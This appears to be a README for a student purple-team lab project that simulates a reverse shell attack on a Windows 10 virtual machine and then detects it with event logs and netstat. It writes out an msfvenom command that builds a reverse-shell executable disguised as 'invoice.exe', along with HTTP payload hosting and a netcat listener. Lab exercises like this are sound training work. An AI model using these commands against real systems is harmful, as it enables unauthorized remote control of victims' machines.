# 🔐 Reverse Shell Attack & Detection (Purple Team Project)

## 📌 Overview

This project demonstrates a complete **reverse shell attack simulation** in a controlled virtual lab environment using:

* **Kali Linux** (Attacker)
* **Windows 10** (Victim)

The project follows a **Purple Team approach**, combining both offensive (Red Team) execution and defensive (Blue Team) analysis to understand the full attack lifecycle.

---

## 🎯 Objectives

* Simulate a reverse shell attack
* Deliver payload using HTTP server
* Establish remote access using Netcat
* Analyze logs using Windows Event Viewer
* Identify network-based Indicators of Compromise (IoCs)

---

## 🛠️ Tools & Technologies

* `msfvenom` – Payload generation
* `Netcat` – Reverse shell listener
* `Python HTTP Server` – Payload delivery
* `Windows Event Viewer` – Log analysis
* `netstat` – Network monitoring

---

## ⚙️ Lab Setup

| Component   | Details        |
| ----------- | -------------- |
| Attacker    | Kali Linux     |
| Victim      | Windows 10     |
| Attacker IP | 192.168.29.114 |
| Victim IP   | 192.168.29.116 |
| Network     | Host-only      |

---

## ⚔️ Attack Workflow

1. **Payload Generation**

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.29.114 LPORT=4444 -f exe > invoice.exe
```

2. **Payload Hosting**

```bash
python3 -m http.server 8080
```

3. **Listener Setup**

```bash
nc -lvnp 4444
```

4. **Execution**

* Victim downloads and executes payload
* Reverse shell connection is established

---

## 🧪 Results

* Reverse shell successfully established
* Remote command execution achieved
* Network connection observed on port **4444**
* Persistence attempt failed due to lack of privileges
* Privilege escalation attempts were blocked

---

## 🛡️ Detection & Analysis

### 📊 Event Logs (Windows)

* **4624** → Successful logon
* **4688** → Process creation
* **4672** → Privileged logon

### 🌐 Network Evidence

```bash
netstat -ano
```

* Established connection between attacker and victim
* Suspicious outbound traffic on port **4444**

---

## 📸 Screenshots

### Reverse Shell

![Reverse Shell](images/reverse_shell.jpeg)

### Payload Generation

![msfvenom](images/msfvenom.jpeg)

### HTTP Server

![HTTP Server](images/http_server.jpeg)

### Netstat Output

![Netstat](images/netstat.jpeg)

### Event Logs

![Event 4624](images/event_4624.jpeg)
![Event 4672](images/event_4672.jpeg)

### Browser Warning

![Browser Block](images/browser_block.jpeg)

---

## 🧠 Key Learnings

* Reverse shells bypass inbound firewall restrictions
* Least privilege significantly limits attacker capabilities
* Logs provide strong forensic evidence of attacks
* Network monitoring is critical for detection
* Antivirus and browser protections act as first-line defense

---

## 📐 Architecture

![Architecture](images/architecture.png)

---

## 🚀 Future Enhancements

* SIEM integration (ELK / Splunk)
* Sigma rule creation
* YARA rule development
* Advanced payload obfuscation
* Automated detection alerts

---

## ⚠️ Disclaimer

This project was conducted in a **controlled virtual lab environment** for educational purposes only.
Do not use these techniques on unauthorized systems.

---

## 👤 Author

**V Ramya Balaa**
Disclaimer :
This project is strictly for educational and ethical cybersecurity research purposes.